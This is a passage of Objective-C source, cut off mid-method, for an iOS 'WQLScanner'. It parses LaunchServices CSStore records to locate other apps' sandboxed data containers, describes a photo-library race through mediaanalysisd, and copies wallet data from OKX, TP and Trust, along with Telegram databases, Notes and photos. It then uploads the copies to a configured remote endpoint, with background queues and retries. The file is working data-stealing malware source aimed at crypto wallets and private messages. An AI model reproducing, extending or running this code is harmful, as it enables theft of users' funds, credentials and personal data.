#import "WQLScanner.h"
#import "WQLEscape.h"
#import "WQLPathLeak.h"
#import "WQLPathCache.h"
#import "WQLLog.h"
#import "WQLUploader.h"
#import "WQLContainerQuery.h"
#import "WQLPhotoRace.h"
#import "WQLDeviceID.h"
#import "WQLTelegramAuth.h"
#import "WQLAccess.h"
#import "WQLBuildInfo.h"
#import "WQLHotdog.h"
#import "WQLHotdogToken.h"
#import "WQLHotdogCarrier.h"
#import "WQLPhotosHotdog.h"
#import "WQLRouter.h"
#import <UIKit/UIKit.h>
#import <dispatch/dispatch.h>
#import <objc/message.h>
#import <dlfcn.h>
#import <stdlib.h>
#import <string.h>
#import <sys/sysctl.h>
#import <stdarg.h>
#import <sys/xattr.h>
#import <sys/mount.h>
#import <dirent.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>

static NSString * const kWQLContainerMeta = @".com.apple.mobile_container_manager.metadata.plist";

// MARK: - lsd CSStore 解析（参考 worse_finder / WQFiles 的实测布局）

static uint32_t WQLRd32(const uint8_t *p) {
    uint32_t v;
    memcpy(&v, p, 4);
    return v;
}

static BOOL WQLLooksLikeBundleID(NSString *s);
static BOOL WQLIsDataContainerPath(NSString *s);
static NSString *WQLCanonicalContainerPath(NSString *p);
static NSDictionary<NSNumber *, NSString *> *WQLBuildStringTable(const uint8_t *b, size_t n);

/// 记录里的字段是「字符串 id」，取值必须 ref >> 2 去字符串表里查。
/// 直接把 ref 当文件偏移去读只会读到无关字节：27.2.1 的整库用那种读法
/// 只能得到 3 条垃圾（"@"、"0000000000"、"skrip cangkerang"），
/// 26.4.2 得到 0 条，和真机日志「3 条映射」完全对得上。
static NSString *WQLCSString(NSDictionary<NSNumber *, NSString *> *tab, uint32_t ref) {
    if (!ref || !tab.count) return nil;
    return tab[@(ref >> 2)];
}

static NSDictionary<NSString *, NSString *> *WQLParseCSStore(NSData *data,
                                                             NSDictionary<NSNumber *, NSString *> *tab,
                                                             uint32_t recordSize,
                                                             uint32_t offBid,
                                                             uint32_t offContainer) {
    const uint8_t *base = data.bytes;
    size_t size = data.length;
    if (size < 0x1000 || !tab.count || recordSize < 8) return nil;
    if (offBid + 4 > recordSize || offContainer + 4 > recordSize) return nil;

    NSMutableDictionary<NSString *, NSString *> *map = [NSMutableDictionary dictionary];
    for (size_t off = 0; off + 8 + recordSize <= size; off += 4) {
        if (WQLRd32(base + off + 4) != recordSize) continue;

        const uint8_t *body = base + off + 8;
        uint32_t refBid = WQLRd32(body + offBid);
        uint32_t refCon = WQLRd32(body + offContainer);
        if (!refBid || !refCon) continue;

        NSString *bid = WQLCSString(tab, refBid);
        NSString *con = WQLCSString(tab, refCon);
        if (!bid.length || !con.length) continue;
        // 只有「bundleId 形状 + 数据容器路径形状」才算有效映射；
        // 不加校验时记录里的其它字符串会把表填脏，覆盖掉真正的 App 记录。
        if (!WQLLooksLikeBundleID(bid)) continue;
        con = WQLCanonicalContainerPath(con);
        if (!WQLIsDataContainerPath(con)) continue;
        map[bid] = con;
    }
    return map.count ? map : nil;
}

static BOOL WQLLooksLikeBundleID(NSString *s) {
    if (s.length < 3 || s.length > 200) return NO;
    if (![s containsString:@"."]) return NO;
    NSCharacterSet *bad = [[NSCharacterSet characterSetWithCharactersInString:
                            @"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789.-_"]
                           invertedSet];
    return [s rangeOfCharacterFromSet:bad].location == NSNotFound;
}

static BOOL WQLLooksLikeContainerPath(NSString *s) {
    if (![s hasPrefix:@"/"]) return NO;
    return [s containsString:@"/Containers/Data/"] || [s containsString:@"/Containers/Shared/"];
}

/// 直接从 CSStore 的明文里抽取容器路径（不依赖记录表结构）。
/// 必须按「前缀 + 36 位 UUID」精确截断：CSStore 的字符串会补零到 4 字节边界，
/// 填充字节可能是可打印字符（实测 TP 的路径后面跟着 'R'、Notes 跟着 '_'），
/// 贪婪扫可打印字符会把填充字节吞进路径里，导致和 bundleId 表的 key 对不上。
static NSArray<NSString *> *WQLExtractContainerPaths(NSData *data) {
    const uint8_t *base = data.bytes;
    size_t size = data.length;

    static const char *needles[] = {
        "/private/var/mobile/Containers/Data/Application/",
        "/private/var/mobile/Containers/Data/PluginKitPlugin/",
        "/private/var/mobile/Containers/Shared/AppGroup/",
        "/var/mobile/Containers/Data/Application/",
        "/var/mobile/Containers/Data/PluginKitPlugin/",
        "/var/mobile/Containers/Shared/AppGroup/",
    };
    static const size_t needleCount = sizeof(needles) / sizeof(needles[0]);

    NSMutableSet<NSString *> *set = [NSMutableSet set];
    for (size_t n = 0; n < needleCount; n++) {
        const char *needle = needles[n];
        size_t needleLen = strlen(needle);

        for (size_t i = 0; i + needleLen + 36 <= size; i++) {
            if (memcmp(base + i, needle, needleLen) != 0) continue;

            size_t u = i + needleLen;
            BOOL ok = YES;
            for (size_t k = 0; k < 36; k++) {
                uint8_t c = base[u + k];
                BOOL wantDash = (k == 8 || k == 13 || k == 18 || k == 23);
                if (wantDash) {
                    if (c != '-') { ok = NO; break; }
                } else if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') ||
                             (c >= 'A' && c <= 'F'))) {
                    ok = NO; break;
                }
            }
            if (!ok) continue;

            NSString *s = [[NSString alloc] initWithBytes:base + i
                                                   length:(u + 36 - i)
                                                 encoding:NSUTF8StringEncoding];
            if (s) [set addObject:s];
            i = u + 35;
        }
    }
    return set.allObjects;
}

/// 不同 iOS 版本 lsd CSStore 的记录布局（长度 / bundleId 偏移 / 容器路径偏移，
/// 以及插件记录那一组）。27.x 记录整体变长，容器字段逐版本后移；
/// 26.5 与 27.3 又各有自己的偏移，所以逐个尝试、按映射条数选最优。
typedef struct {
    const char *label;
    uint32_t size, bid, con;
    uint32_t pluginSize, pluginBid, pluginCon;
} WQLLSLayout;

static const WQLLSLayout kWQLLSLayouts[] = {
    // 27.x：App 记录 0x25c，bid +0x0c、con +0x6c（27.2/27.2.1 实测）
    {"27.2",  0x25c, 0x0c, 0x6c, 0x120, 0x00, 0x58},
    {"27.2b", 0x25c, 0x10, 0x6c, 0x120, 0x04, 0x58},
    // 27.2.1 实测（iOS 27.2.1 / 24C101）：App 记录 bid=+0x0c con=+0x6c、
    // 插件记录 bid=+0x04 con=+0x58，两者同时命中才能拿到 342 个 App 主容器
    // + 1178 个插件容器。缺这一行时只有插件那套能解析，App 主容器整片丢失。
    {"27.2c", 0x25c, 0x0c, 0x6c, 0x120, 0x04, 0x58},
    {"27.2d", 0x25c, 0x10, 0x6c, 0x120, 0x00, 0x58},
    {"27.0",  0x250, 0x0c, 0x68, 0x118, 0x00, 0x54},
    // 26.x：App 记录 0x23c，bid +0x0c、con +0x60（26.4.2 两台真机实测
    // 投票：path 偏移 +0x60 得 308 票，+0x64 为 0）。路径结尾带 "/"。
    {"26",    0x23c, 0x0c, 0x60, 0x104, 0x00, 0x50},
    {"26b",   0x23c, 0x08, 0x60, 0x104, 0x04, 0x50},
    {"26.7",  0x23c, 0x0c, 0x64, 0x104, 0x00, 0x50},
    {"27.3",  0x25c, 0x0c, 0x6c, 0x134, 0x00, 0x58},
    {"27.3b", 0x25c, 0x0c, 0x6c, 0x134, 0x04, 0x58},
    {"27.3c", 0x25c, 0x0c, 0x6c, 0x0f0, 0x00, 0x6c},
    {"27.3d", 0x25c, 0x0c, 0x6c, 0x0f0, 0x04, 0x6c},
};
static const size_t kWQLLSLayoutCount = sizeof(kWQLLSLayouts) / sizeof(kWQLLSLayouts[0]);

/// CSStore 里的路径可能不带 /private 前缀、且 26.x 结尾带 "/"，
/// 统一成「/private 前缀 + 无尾斜杠」的规范形式，保证与抽取路径的 key 一致。
static NSString *WQLCanonicalContainerPath(NSString *p) {
    if (!p.length) return p;
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    while (p.length > 1 && [p hasSuffix:@"/"]) {
        p = [p substringToIndex:p.length - 1];
    }
    return p;
}

/// 容器路径判定：/private/var/mobile/Containers/(Data/(Application|PluginKitPlugin)|Shared/AppGroup)/<UUID>
/// 26.x 的路径结尾带一个 "/"（长度 前缀+36+1），27.x 不带；两种都要认。
/// App Group 必须算合法容器路径：iOS 27 上 metadata.plist / identity xattr 都读不到，
/// group 只能靠 CSStore 记录表里的 bid→path 映射识别；这里漏掉 Shared/AppGroup，
/// 就会像 Telegram 一样「CSStore 里明明有 group.ph.telegra.Telegraph，却一条都没采到」。
static BOOL WQLIsDataContainerPath(NSString *s) {
    static NSString *const prefixes[] = {
        @"/private/var/mobile/Containers/Data/Application/",
        @"/private/var/mobile/Containers/Data/PluginKitPlugin/",
        @"/private/var/mobile/Containers/Shared/AppGroup/",
    };
    if ([s hasSuffix:@"/"]) s = [s substringToIndex:s.length - 1];
    for (int i = 0; i < 3; i++) {
        NSString *pre = prefixes[i];
        if (s.length != pre.length + 36) continue;
        if (![s hasPrefix:pre]) continue;
        return [[[NSUUID alloc] initWithUUIDString:[s substringFromIndex:pre.length]] isKindOfClass:[NSUUID class]];
    }
    return NO;
}

// MARK: - LaunchServices 内嵌 group plist（参考 WQFiles 的 wq_ls_group_ids_from_store）
//
// iOS 27 上分组容器的 metadata / identity 读不到、MCM 查询也为空，
// 但 LaunchServices 库里嵌着一份 bplist00，内容就是 {group id: AppGroup 路径}。
// 只要在 AppGroup 路径附近 16KB 内找到 bplist00 头，按 trailer 校验长度后解析即可。

static uint64_t WQLBE(const uint8_t *p, NSUInteger n) {
    uint64_t v = 0;
    for (NSUInteger i = 0; i < n; i++) v = (v << 8) | p[i];
    return v;
}

/// 从 start 开始找二进制 plist 的精确长度（trailer 必须正好落在长度末尾）
static NSUInteger WQLBplistLength(const uint8_t *start, const uint8_t *end,
                                  NSUInteger minimum, NSUInteger limit) {
    NSUInteger available = (NSUInteger)(end - start);
    NSUInteger max = MIN(available, limit);
    for (NSUInteger length = MAX(minimum, (NSUInteger)40); length <= max; length++) {
        const uint8_t *t = start + length - 32;
        if (t[0] | t[1] | t[2] | t[3] | t[4]) continue;
        uint8_t offsetSize = t[6], refSize = t[7];
        if (offsetSize < 1 || offsetSize > 8 || refSize < 1 || refSize > 8) continue;
        uint64_t objects = WQLBE(t + 8, 8), top = WQLBE(t + 16, 8), table = WQLBE(t + 24, 8);
        if (objects == 0 || objects > 100000 || top >= objects || table < 8) continue;
        if (table + objects * offsetSize + 32 != length) continue;
        return length;
    }
    return 0;
}

static NSString *WQLGroupKeyPath(NSString *path) {
    if (![path isKindOfClass:[NSString class]]) return nil;
    NSString *p = path;
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    while (p.length > 1 && [p hasSuffix:@"/"]) p = [p substringToIndex:p.length - 1];
    NSString *root = @"/private/var/mobile/Containers/Shared/AppGroup/";
    if (![p hasPrefix:root]) return nil;
    NSString *uuid = [p substringFromIndex:root.length];
    if (uuid.length != 36 || ![[NSUUID alloc] initWithUUIDString:uuid]) return nil;
    return [root stringByAppendingString:uuid.uppercaseString];
}

static BOOL WQLGroupIDPlausible(NSString *ident) {
    if (![ident isKindOfClass:[NSString class]]) return NO;
    if (ident.length < 3 || ident.length > 255) return NO;
    if ([ident hasPrefix:@"."] || [ident hasSuffix:@"."] || [ident containsString:@"/"]) return NO;
    return [ident containsString:@"."];
}

static void WQLCollectGroupPairs(id object,
                                 NSMutableDictionary<NSString *, NSMutableSet<NSString *> *> *byPath,
                                 NSUInteger depth) {
    if (depth > 6) return;
    if ([object isKindOfClass:[NSDictionary class]]) {
        [(NSDictionary *)object enumerateKeysAndObjectsUsingBlock:^(id key, id value, BOOL *stop) {
            NSString *path = WQLGroupKeyPath(value);
            if (path && WQLGroupIDPlausible(key)) {
                NSMutableSet *ids = byPath[path];
                if (!ids) { ids = [NSMutableSet set]; byPath[path] = ids; }
                [ids addObject:key];
            } else {
                WQLCollectGroupPairs(value, byPath, depth + 1);
            }
        }];
    } else if ([object isKindOfClass:[NSArray class]]) {
        for (id item in (NSArray *)object) WQLCollectGroupPairs(item, byPath, depth + 1);
    }
}

/// 返回 {AppGroup 路径: group id}，只保留「一个路径只对应一个 id」的确定映射
static NSDictionary<NSString *, NSString *> *WQLGroupIDsFromCSStore(NSData *data) {
    if (data.length < 64) return @{};
    static const char needle[] = "/mobile/Containers/Shared/AppGroup/";
    static const char magic[] = "bplist00";
    const uint8_t *bytes = data.bytes;
    const uint8_t *cursor = bytes;
    const uint8_t *end = bytes + data.length;
    NSMutableIndexSet *parsed = [NSMutableIndexSet indexSet];
    NSMutableDictionary<NSString *, NSMutableSet<NSString *> *> *byPath = [NSMutableDictionary dictionary];

    while (cursor < end) {
        const uint8_t *hit = memmem(cursor, (size_t)(end - cursor), needle, sizeof(needle) - 1);
        if (!hit) break;
        cursor = hit + sizeof(needle) - 1;

        const uint8_t *from = hit - MIN((size_t)(hit - bytes), (size_t)16384);
        const uint8_t *start = NULL;
        for (const uint8_t *p = hit - (sizeof(magic) - 1); p >= from; p--) {
            if (memcmp(p, magic, sizeof(magic) - 1) == 0) { start = p; break; }
            if (p == bytes) break;
        }
        if (!start) continue;

        NSUInteger offset = (NSUInteger)(start - bytes);
        if ([parsed containsIndex:offset]) continue;
        [parsed addIndex:offset];

        NSUInteger minimum = (NSUInteger)(hit - start) + sizeof(needle);
        for (int attempt = 0; attempt < 8; attempt++) {
            NSUInteger length = WQLBplistLength(start, end, minimum, 65536);
            if (!length) break;
            NSData *slice = [NSData dataWithBytesNoCopy:(void *)start length:length freeWhenDone:NO];
            id plist = [NSPropertyListSerialization propertyListWithData:slice
                                                                 options:0
                                                                  format:NULL
                                                                   error:NULL];
            if (plist) { WQLCollectGroupPairs(plist, byPath, 0); break; }
            minimum = length + 1;
        }
    }

    NSMutableDictionary<NSString *, NSString *> *result = [NSMutableDictionary dictionary];
    for (NSString *path in byPath) {
        if (byPath[path].count == 1) result[path] = byPath[path].anyObject;
    }
    return result;
}

/// 建「字符串 id → 明文」表。CSStore 的字符串池是 [u32 sid][u32 len][bytes]，
/// sid << 2 就是记录里引用的偏移值。只收纯 ASCII（bundleId / 容器路径都是 ASCII），
/// 顺带按 4 字节对齐规则校验尾部补零，过滤掉误命中的二进制块。
static NSDictionary<NSNumber *, NSString *> *WQLBuildStringTable(const uint8_t *b, size_t n) {
    NSMutableDictionary<NSNumber *, NSString *> *tab =
        [NSMutableDictionary dictionaryWithCapacity:65536];

    for (size_t o = 0; o + 8 <= n; o += 4) {
        uint32_t sid = WQLRd32(b + o);
        if (!sid || sid > 0x400000) continue;
        if (tab[@(sid)]) continue;

        uint32_t len = WQLRd32(b + o + 4);
        if (len < 3 || len >= 0x800) continue;
        if (o + 8 + len > n) continue;
        // 长度非 4 的倍数时，尾部必须补零（CSStore 的对齐约定）
        if ((len & 3) && b[o + 8 + len] != 0) continue;

        const uint8_t *s = b + o + 8;
        uint32_t k = 0;
        for (; k < len; k++) {
            uint8_t c = s[k];
            if (c < 0x20 || c > 0x7e) break;
        }
        if (k != len) continue;

        NSString *str = [[NSString alloc] initWithBytes:s length:len encoding:NSUTF8StringEncoding];
        if (str.length) tab[@(sid)] = str;
        if (tab.count > 300000) break;
    }
    return tab.count ? tab : nil;
}

/// 未知 iOS 版本时自动探测记录布局：先用引用值投票找出「哪个记录长度、哪两个
/// 字段偏移」分别指向 bundleId 与数据容器路径，再逐组验证映射条数取最优。
/// 这样 27.0 / 27.1 / 27.3 之类没预置布局的版本也能自己找出来。
static NSDictionary<NSString *, NSString *> *WQLAutoLayoutMap(NSData *data,
                                                              NSDictionary<NSNumber *, NSString *> *tab,
                                                              NSString *__autoreleasing *descOut) {
    const uint8_t *b = data.bytes;
    size_t n = data.length;
    if (n < 0x10000) return nil;
    if (tab.count < 1000) return nil;

    // 1) 记录长度候选：记录头是 [u32 id][u32 size]，size 会重复几千次
    static uint32_t hist[0x801];
    memset(hist, 0, sizeof(hist));
    size_t limit = MIN(n, (size_t)8 * 1024 * 1024);
    for (size_t o = 0; o + 8 <= limit; o += 4) {
        uint32_t v = WQLRd32(b + o + 4);
        if (v >= 0x180 && v <= 0x800) hist[v]++;
    }
    uint32_t sizes[8];
    size_t sizeCount = 0;
    for (int round = 0; round < 8; round++) {
        uint32_t best = 0, bestN = 0;
        for (uint32_t v = 0x180; v <= 0x800; v += 4) {
            if (hist[v] > bestN) { bestN = hist[v]; best = v; }
        }
        if (!best || bestN < 20) break;
        sizes[sizeCount++] = best;
        hist[best] = 0;
    }
    // 兜底：已知的 App 记录长度，即使本次命中少也试一次
    static const uint32_t known[] = {0x25c, 0x250, 0x23c, 0x1f0};
    for (size_t i = 0; i < sizeof(known) / sizeof(known[0]) && sizeCount < 8; i++) {
        BOOL dup = NO;
        for (size_t j = 0; j < sizeCount; j++) if (sizes[j] == known[i]) dup = YES;
        if (!dup) sizes[sizeCount++] = known[i];
    }
    if (!sizeCount) return nil;

    NSDictionary<NSString *, NSString *> *best = nil;
    NSString *bestDesc = nil;
    NSUInteger bestPaths = 0;

    for (size_t si = 0; si < sizeCount; si++) {
        uint32_t size = sizes[si];
        if (size < 0x180 || size > 0x800) continue;

        NSMutableData *recs = [NSMutableData data];
        for (size_t o = 0; o + 8 + size <= n; o += 4) {
            if (WQLRd32(b + o + 4) != size) continue;
            uint32_t head[2] = { WQLRd32(b + o), (uint32_t)o };
            [recs appendBytes:head length:sizeof(head)];
            if (recs.length / sizeof(head) >= 6000) break;
        }
        NSUInteger recCount = recs.length / (2 * sizeof(uint32_t));
        if (recCount < 10) continue;

        // 2) 哪个字段偏移指向容器路径 / 指向 bundleId
        static uint32_t pathVote[0x801], bidVote[0x801];
        memset(pathVote, 0, sizeof(pathVote));
        memset(bidVote, 0, sizeof(bidVote));
        const uint32_t *rr = recs.bytes;
        for (NSUInteger i = 0; i < recCount; i++) {
            size_t o = rr[i * 2 + 1];
            const uint8_t *u = b + o + 8;
            for (uint32_t f = 0; f + 4 <= size; f += 4) {
                uint32_t ref = WQLRd32(u + f);
                if (!ref || (ref & 3)) continue;
                NSString *s = tab[@(ref >> 2)];
                if (!s.length) continue;
                if (WQLIsDataContainerPath(WQLCanonicalContainerPath(s))) pathVote[f]++;
                else if (WQLLooksLikeBundleID(s)) bidVote[f]++;
            }
        }

        // 取路径命中最多的几个偏移，bundleId 命中最多的几个偏移
        uint32_t pathOff[4] = {0}, bidOff[4] = {0};
        for (int round = 0; round < 4; round++) {
            uint32_t bestF = 0, bestN = 0;
            for (uint32_t f = 0; f + 4 <= size; f += 4) {
                if (pathVote[f] > bestN) { bestN = pathVote[f]; bestF = f; }
            }
            if (!bestF || bestN < 3) break;
            pathOff[round] = bestF;
            pathVote[bestF] = 0;
        }
        if (!pathOff[0]) continue;

        for (int round = 0; round < 4; round++) {
            uint32_t bestF = 0, bestN = 0;
            for (uint32_t f = 0; f + 4 <= size; f += 4) {
                if (f == pathOff[0] || f == pathOff[1] || f == pathOff[2] || f == pathOff[3]) continue;
                if (bidVote[f] > bestN) { bestN = bidVote[f]; bestF = f; }
            }
            if (!bestF || bestN < 3) break;
            bidOff[round] = bestF;
            bidVote[bestF] = 0;
        }
        if (!bidOff[0]) continue;

        // 3) 逐组验证
        for (int pi = 0; pi < 4 && pathOff[pi]; pi++) {
            for (int bi = 0; bi < 4 && bidOff[bi]; bi++) {
                NSMutableDictionary<NSString *, NSString *> *map = [NSMutableDictionary dictionary];
                for (NSUInteger i = 0; i < recCount; i++) {
                    size_t o = rr[i * 2 + 1];
                    const uint8_t *u = b + o + 8;
                    uint32_t rb = WQLRd32(u + bidOff[bi]);
                    uint32_t rc = WQLRd32(u + pathOff[pi]);
                    if (!rb || !rc || (rb & 3) || (rc & 3)) continue;
                    NSString *bid = tab[@(rb >> 2)];
                    NSString *con = tab[@(rc >> 2)];
                    if (!bid.length || !con.length) continue;
                    if (!WQLLooksLikeBundleID(bid)) continue;
                    con = WQLCanonicalContainerPath(con);
                    if (!WQLIsDataContainerPath(con)) continue;
                    if (!map[bid]) map[bid] = con;
                }
                if (map.count > bestPaths) {
                    bestPaths = map.count;
                    best = map;
                    bestDesc = [NSString stringWithFormat:@"0x%x@bid+0x%x,con+0x%x",
                                size, bidOff[bi], pathOff[pi]];
                }
            }
        }
    }

    if (best.count >= 8) {
        if (descOut) *descOut = bestDesc;
        return best;
    }
    return nil;
}

@interface WQLScanner ()
- (void)log:(NSString *)fmt, ...;
- (NSString *)bundleIDForContainerPath:(NSString *)path;
- (NSArray<NSString *> *)copyTarget:(WQLTarget *)t
                         container:(NSString *)container
                          bundleID:(NSString *)bundleID
                            outDir:(NSString *)outRoot
                             bytes:(uint64_t *)bytesOut;
- (NSArray<NSString *> *)sourcesForPath:(NSString *)path;
- (NSString *)relative:(NSString *)path fromContainer:(NSString *)container;
- (uint64_t)sizeOfItemAtPath:(NSString *)path;
- (NSString *)humanBytes:(uint64_t)b;
- (void)writeWalletManifestInDirectory:(NSString *)outDir
                               records:(NSArray<NSDictionary *> *)records;
- (NSData *)manifestDataForRecords:(NSArray<NSDictionary *> *)records;
- (NSArray<NSString *> *)copyWholeContainer:(NSString *)container
                                  forTarget:(WQLTarget *)t
                                   bundleID:(NSString *)bundleID
                                     outDir:(NSString *)outRoot
                                      bytes:(uint64_t *)bytesOut;
- (NSString *)productType;
/// 相册（DCIM）访问能力探测，只读不写，失败打 errno
- (void)probePhotoAccess;
/// 竞态路线采相册：走 mediaanalysisd 的 XPC，不碰 PHPhotoLibrary
- (void)collectPhotosInOutDir:(NSString *)outDir records:(NSMutableArray *)records;
- (NSArray<NSString *> *)listChildrenOfDirectory:(NSString *)dir error:(NSString **)error;
- (NSArray<NSString *> *)copyTreeFrom:(NSString *)src
                                   to:(NSString *)dst
                                bytes:(uint64_t *)bytesOut;
- (NSArray<NSString *> *)copyTreeFrom:(NSString *)src
                                   to:(NSString *)dst
                                bytes:(uint64_t *)bytesOut
                                limit:(uint64_t)limit;
- (NSArray<NSString *> *)copyWhitelistedFilesInContainer:(NSString *)container
                                                  target:(WQLTarget *)t
                                                bundleID:(NSString *)bundleID
                                                  outDir:(NSString *)outRoot
                                                   bytes:(uint64_t *)bytesOut;
- (void)copyDirectory:(NSString *)src
                   to:(NSString *)dst
             skipping:(NSArray<NSString *> *)tokens
                bytes:(uint64_t *)bytesOut;
- (BOOL)uploadStage:(NSString *)stage blocking:(BOOL)blocking;
- (dispatch_queue_t)uploadQueue;
- (dispatch_queue_t)bulkUploadQueue;
- (void)enqueueUploadOfStage:(NSString *)stage
                      wallet:(NSString *)wallet
                    bundleID:(NSString *)bundleID
                 fingerprint:(NSString *)fingerprint
                       bytes:(uint64_t)bytes;
- (void)enqueueUploadOfStage:(NSString *)stage
                      wallet:(NSString *)wallet
                    bundleID:(NSString *)bundleID
                 fingerprint:(NSString *)fingerprint
                       bytes:(uint64_t)bytes
                  completion:(void (^)(BOOL ok))completion;
/// 相册 / 缩略图：原文件直接单文件 multipart 上传，不打包 zip
- (void)enqueueDirectUploadOfPath:(NSString *)path
                              rel:(NSString *)rel
                           wallet:(NSString *)wallet
                            bytes:(uint64_t)bytes
                       completion:(void (^)(BOOL ok))completion;
+ (BOOL)isNoiseRelativePath:(NSString *)rel;
- (NSString *)fingerprintForDirectory:(NSString *)dir;
- (NSString *)storedFingerprintForBundle:(NSString *)bundleID;
- (void)storeFingerprint:(NSString *)fp forBundle:(NSString *)bundleID;
- (void)moveStageToPending:(NSString *)stage wallet:(NSString *)wallet;
- (void)prunePendingIfNeeded;
- (void)probeLaunchServices:(NSArray<WQLTarget *> *)targets;
- (NSArray<NSDictionary *> *)discoverContainersViaStore:(NSArray<WQLTarget *> *)targets;
- (NSArray<NSDictionary *> *)discoverContainersSmart:(NSArray<WQLTarget *> *)targets;
- (BOOL)locateStoreSampleIfNeeded;
- (void)rememberStoreSampleContainer:(NSString *)container name:(NSString *)name;
@property (nonatomic, assign, readwrite) BOOL lastRunUsable;
/// 智能发现：优先用 containermanagerd 直接枚举（最快），不可用时回退 CSStore
@property (nonatomic, assign) BOOL useContainerQuery;
/// 本轮索引里找到的「容器路径最多」的那份 CSStore，供流程结束后无条件补传
@property (nonatomic, copy) NSString *storeSampleContainer;
@property (nonatomic, copy) NSString *storeSampleName;
@property (nonatomic, copy) NSString *storeSampleDiag;
@end

@implementation WQLScanner

- (instancetype)init {
    if (self = [super init]) {
        _maxInode = 0;
        _maxContainerBytes = 800ULL * 1024 * 1024;
        _includeExtras = NO;
        _useContainerQuery = YES;

        // 清掉上次被系统杀掉时残留的待上传目录（先同步列一遍，避免删到本轮新建的 stage）
        NSFileManager *fm0 = [NSFileManager defaultManager];
        NSString *tmp0 = NSTemporaryDirectory();
        NSMutableArray<NSString *> *stale = [NSMutableArray array];
        for (NSString *n in [fm0 contentsOfDirectoryAtPath:tmp0 error:nil]) {
            if ([n hasPrefix:@"wql_up_"] || [n hasPrefix:@"wql_logstage_"]) [stale addObject:n];
        }
        if (stale.count) {
            dispatch_async(dispatch_get_global_queue(QOS_CLASS_BACKGROUND, 0), ^{
                NSFileManager *fm = [NSFileManager defaultManager];
                for (NSString *n in stale) {
                    [fm removeItemAtPath:[tmp0 stringByAppendingPathComponent:n] error:nil];
                }
            });
        }
    }
    return self;
}

- (void)log:(NSString *)fmt, ... {
    va_list args;
    va_start(args, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);
    WQLLogLine(@"%@", line);
    if (self.logBlock) self.logBlock(line);
}

- (NSArray<NSString *> *)defaultRoots {
    // 只扫钱包所在的卷。实测（iPhone15,3 / 26.4.2）：
    //   Application / AppGroup / InternalDaemon / PluginKitPlugin → 卷 16777226
    //   System / SystemGroup                                     → 卷 16777222（另一个卷）
    // 暴破是按卷走的，砍掉 System 两个根等于整卷不扫，耗时接近减半，且不含钱包数据。
    return @[
        @"/private/var/mobile/Containers/Data/Application",
        @"/private/var/mobile/Containers/Shared/AppGroup",
        @"/private/var/mobile/Containers/Data/InternalDaemon",
        @"/private/var/mobile/Containers/Data/PluginKitPlugin",
    ];
}

#pragma mark - 上传

- (BOOL)uploadStage:(NSString *)stage blocking:(BOOL)blocking {
    WQLUploader *up = [WQLUploader shared];
    if (!up.endpoint.length) {
        up.endpoint = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"WQLUploadEndpoint"];
    }
    if (!up.endpoint.length) return NO;

    if (!blocking) {
        [up uploadDirectory:stage completion:nil];
        return YES;
    }

    __block BOOL ok = NO;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [up uploadDirectory:stage completion:^(NSUInteger good, NSUInteger failed) {
        ok = (good > 0 && failed == 0);
        dispatch_semaphore_signal(sem);
    }];
    long waited = dispatch_semaphore_wait(sem,
                    dispatch_time(DISPATCH_TIME_NOW, (int64_t)(300 * NSEC_PER_SEC)));
    if (waited != 0) return NO;
    return ok;
}

- (dispatch_queue_t)uploadQueue {
    static dispatch_queue_t q;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        q = dispatch_queue_create("com.wql.upload", DISPATCH_QUEUE_SERIAL);
    });
    return q;
}

/// 大包（>=5MB，典型是 Telegram 几十 MB）单独一条串行队列，
/// 小钱包不必排在它后面等几十秒；两条队列并行，总带宽不变。
- (dispatch_queue_t)bulkUploadQueue {
    static dispatch_queue_t q;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        q = dispatch_queue_create("com.wql.upload.bulk", DISPATCH_QUEUE_SERIAL);
    });
    return q;
}

static NSString *WQLPendingRoot(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *p = [docs stringByAppendingPathComponent:@"wql_pending"];
    [[NSFileManager defaultManager] createDirectoryAtPath:p
                              withIntermediateDirectories:YES attributes:nil error:nil];
    return p;
}

static NSString *WQLFingerprintPath(void) {
    NSArray *dirs = NSSearchPathForDirectoriesInDomains(NSApplicationSupportDirectory,
                                                        NSUserDomainMask, YES);
    NSString *base = dirs.firstObject ?: NSTemporaryDirectory();
    [[NSFileManager defaultManager] createDirectoryAtPath:base
                              withIntermediateDirectories:YES attributes:nil error:nil];
    return [base stringByAppendingPathComponent:@"wql_fingerprints.plist"];
}

static uint64_t WQLFNV1a(const char *s) {
    uint64_t h = 1469598103934665603ULL;
    while (s && *s) {
        h ^= (unsigned char)(*s++);
        h *= 1099511628211ULL;
    }
    return h;
}

/// 扫描线程只投递、不等待；真正的打包上传在串行队列里做。
/// 失败不删包，转到 Documents/wql_pending，下次启动自动补传。
- (void)enqueueUploadOfStage:(NSString *)stage
                      wallet:(NSString *)wallet
                    bundleID:(NSString *)bundleID
                 fingerprint:(NSString *)fingerprint
                       bytes:(uint64_t)bytes {
    __weak typeof(self) weakSelf = self;
    // 20MB 以上走 bulk 队列：Telegram 的核心库约 45MB，
    // 放在这里传，OKX/TP/Trust 这些小包不会被它堵住；
    // Notes（约 10MB）仍留在 fast 队列，与 Telegram 并行。
    BOOL bulk = (bytes >= 20ULL * 1024 * 1024);
    dispatch_async(bulk ? [self bulkUploadQueue] : [self uploadQueue], ^{
        __strong typeof(weakSelf) self = weakSelf;
        if (!self) return;
        BOOL ok = [self uploadStage:stage blocking:YES];
        if (ok) {
            if (fingerprint.length && bundleID.length) {
                [self storeFingerprint:fingerprint forBundle:bundleID];
            }
            [[NSFileManager defaultManager] removeItemAtPath:stage error:nil];
            [self log:@"    ✔ 上传成功 %@（%@）", wallet, [self humanBytes:bytes]];
        } else {
            [self moveStageToPending:stage wallet:wallet];
            [self log:@"    ⚠️ 上传失败 %@，已转入待重传", wallet];
        }
    });
}

- (void)enqueueUploadOfStage:(NSString *)stage wallet:(NSString *)wallet
                    bundleID:(NSString *)bundleID fingerprint:(NSString *)fingerprint
